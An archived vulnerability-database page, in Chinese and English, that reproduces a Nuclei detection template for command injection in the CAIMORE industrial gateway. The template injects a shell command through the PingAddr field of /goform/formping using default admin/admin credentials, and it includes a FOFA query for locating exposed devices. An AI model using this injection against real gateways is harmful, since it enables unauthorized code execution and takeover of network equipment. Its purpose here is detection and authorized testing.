---
title: 'caimore-gateway-rce: CAIMORE Gateway - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: CAIMORE Gateway
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/caimore-gateway-rce.yaml
biupoc_url: https://poc.biu.life/ti/IRuReVzxMB0mhl8y033O9FnpX-Q79lqJIrD0zRH-kqAwyvyCryF_6lOaW8kCAnsW8TrUY0Tc_RoVobwiGN20IGeW6kMkllMkZQMlZQdDBu8
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/caimore-gateway-rce.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.2
- https://s4e.io/tools/caimore-gateway-remote-code-execution
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://viz.greynoise.io/tags/--vti-bin-authentication-asmx-scanner
---

# caimore-gateway-rce: CAIMORE Gateway - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IRuReVzxMB0mhl8y033O9FnpX-Q79lqJIrD0zRH-kqAwyvyCryF_6lOaW8kCAnsW8TrUY0Tc_RoVobwiGN20IGeW6kMkllMkZQMlZQdDBu8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CAIMORE Gateway
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The gateway of Xiamen Caimao Communication Technology Co., Ltd. is designed with open software architecture. It is a metal shell design, with two Ethernet RJ45 interfaces, and an industrial design wireless gateway using 3G/4G/5G wide area network for Internet communication. There is a command execution vulnerability in the formping file of the gateway of Xiamen Caimao Communication Technology Co., Ltd. An attacker can use this vulnerability to arbitrarily execute code on the server side, write to the back door, obtain server permissions, and then control the entire web server.

## PoC

```yaml
id: caimore-gateway-rce

info:
  name: CAIMORE Gateway - Remote Code Execution
  author: momika233
  severity: high
  description: |
    The gateway of Xiamen Caimao Communication Technology Co., Ltd. is designed with open software architecture. It is a metal shell design, with two Ethernet RJ45 interfaces, and an industrial design wireless gateway using 3G/4G/5G wide area network for Internet communication. There is a command execution vulnerability in the formping file of the gateway of Xiamen Caimao Communication Technology Co., Ltd. An attacker can use this vulnerability to arbitrarily execute code on the server side, write to the back door, obtain server permissions, and then control the entire web server.
  reference:
    - https://www.ctfiot.com/126482.html
  classification:
    cwe-id: CWE-78
  metadata:
    max-request: 2
    fofa-query: app="CAIMORE-Gateway"
  tags: ciamore-gateway,rce,authenticated,intrusive,vuln

http:
  - raw:
      - |
        POST /goform/formping HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}
        Accept-Encoding: gzip

        PingAddr=127.0.0.1%7Cecho%20{{randstr}}&PingPackNumb=1&PingMsg=
      - |
        GET /pingmessages HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}
        Accept-Encoding: gzip

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - "{{randstr}}"

      - type: status
        status:
          - 200
# digest: 490a00463044022047b7be7336615c9dcf23b880a398cdb4f733b44ae4c7b4cfbcaa9e63febc9d6202200c3169db202af4772c95a149c82412a3110dfb7f314f1457b58cbd717e4f608c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_caimore-gateway-rce-caimore-gateway-remote-code-execution.yaml`](../../pocs/2025/2025_caimore-gateway-rce-caimore-gateway-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/caimore-gateway-rce.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.2
- https://s4e.io/tools/caimore-gateway-remote-code-execution
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://viz.greynoise.io/tags/--vti-bin-authentication-asmx-scanner
